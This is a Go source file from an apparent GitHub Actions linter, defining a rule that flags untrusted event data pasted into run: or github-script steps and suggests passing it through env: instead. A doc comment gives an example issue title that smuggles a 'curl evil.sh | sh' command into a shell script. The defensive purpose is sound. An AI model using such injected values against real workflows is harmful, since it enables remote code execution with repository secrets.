package rules

import (
	"fmt"
	"strings"

	"github.com/an2743055-coder/kensa/internal/expr"
	"github.com/an2743055-coder/kensa/internal/workflow"
)

// ScriptInjection (K3) finds untrusted values pasted into a script.
//
// GitHub replaces `${{ ... }}` with its value *before* the shell (or the
// JavaScript of actions/github-script) runs. An issue titled
// `x"; curl evil.sh | sh; echo "` becomes part of the program. The fix is
// to pass the value through an environment variable, which the shell reads
// as data: env: TITLE: ${{ github.event.issue.title }}, then "$TITLE".
type ScriptInjection struct{}

func (ScriptInjection) Meta() Meta {
	return Meta{
		ID:      "K3",
		Name:    "script-injection",
		Default: High,
		Summary: "Untrusted input is pasted into a script with ${{ }}",
		Description: "Issue titles, PR bodies, branch names and commit messages are set by outsiders. " +
			"Written into run: or github-script with ${{ }}, they become code. Pass them through env: instead.",
	}
}

func (r ScriptInjection) Check(w *workflow.Workflow) []Finding {
	var out []Finding
	for _, j := range w.Jobs {
		for _, s := range j.Steps {
			if s.Run != nil {
				out = append(out, r.scan(w, s, *s.Run, "run")...)
			}
			if s.Uses != nil && isGithubScript(s.Uses.Str) {
				if v, ok := s.With["script"]; ok {
					out = append(out, r.scan(w, s, v, "script")...)
				}
			}
		}
	}
	return out
}

func (r ScriptInjection) scan(w *workflow.Workflow, s *workflow.Step, v workflow.Value, where string) []Finding {
	var out []Finding
	seen := map[string]bool{} // one finding per line and value, even if it is used twice there
	for _, e := range expr.Find(v.Str) {
		t, ok := tainted(w, e.Body)
		if !ok {
			continue
		}
		text := v.Str[e.Start:e.End]
		at := w.Locate(v, e.Start, text)
		if k := fmt.Sprint(at.Line, t.ref); seen[k] {
			continue
		} else {
			seen[k] = true
		}
		sev, why := Medium, "fork pull requests get a read-only token and no secrets, so the damage is limited"
		if anyPrivileged(t.events) {
			sev, why = High, "this trigger runs with the repository's secrets and a token that can write"
		} else if len(t.events) == 1 && t.events[0] == "push" {
			why = "only people who can push (or whose commits get merged) control this value"
		}
		name := envName(t.input)
		out = append(out, finding(r.Meta(), sev, w.Path, at,
			fmt.Sprintf("%s in step %q reads %s, which outsiders control (trigger: %s); %s",
				where, s.Label(), t.ref, strings.Join(t.events, ", "), why),
			fmt.Sprintf("Add `%s: %s` under the step's env: and use \"$%s\" in the script instead.", name, text, name)))
	}
	return out
}

func isGithubScript(uses string) bool {
	return strings.HasPrefix(strings.ToLower(uses), "actions/github-script@")
}

// envName suggests an environment variable name for an input path:
// github.event.issue.title -> ISSUE_TITLE.
func envName(path string) string {
	parts := strings.Split(path, ".")
	var keep []string
	for i := len(parts) - 1; i >= 0 && len(keep) < 2; i-- {
		if p := parts[i]; p != "*" && p != "event" && p != "github" {
			keep = append([]string{p}, keep...)
		}
	}
	return strings.ToUpper(strings.ReplaceAll(strings.Join(keep, "_"), "-", "_"))
}
